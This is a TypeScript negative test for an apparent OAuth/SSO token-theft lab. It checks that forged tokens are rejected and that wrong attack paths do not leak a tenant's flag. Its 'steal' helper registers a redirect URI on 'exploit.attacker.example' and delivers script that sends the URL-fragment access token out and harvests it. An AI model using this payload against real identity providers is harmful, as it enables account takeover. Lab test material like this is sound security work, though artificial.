import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const steal = async (c: Awaited<ReturnType<Ctx['enter']>>, client: string, scope: string) => {
  const uri = 'https://exploit.attacker.example/exploit';
  await c.req('/site/clients', {
    method: 'POST',
    headers: { 'x-lab-host': 'id.sso.example' },
    body: JSON.stringify({ client_id: client, redirect_uri: uri }),
  });
  const res = await deliver(
    c,
    "<script>if(location.hash){fetch('/c?'+location.hash.slice(1))}else{location.href='https://id.sso.example/authorize?client_id=" +
      client +
      '&scope=' +
      encodeURIComponent(scope) +
      '&redirect_uri=' +
      encodeURIComponent(uri) +
      "'}</script>",
  );
  const all = [...res.text.matchAll(/access_token=([0-9a-f]+)/g)];
  return all.at(-1)![1]!;
};

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  clean(
    await c.post('/site/api/mobile/session', {
      access_token: await steal(c, 'my-app', 'openid profile'),
    }),
    'foreign client name',
  );
  clean(
    await c.post('/site/api/mobile/session', {
      access_token: await steal(c, 'northwind-tool', 'openid'),
    }),
    'missing profile scope',
  );
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
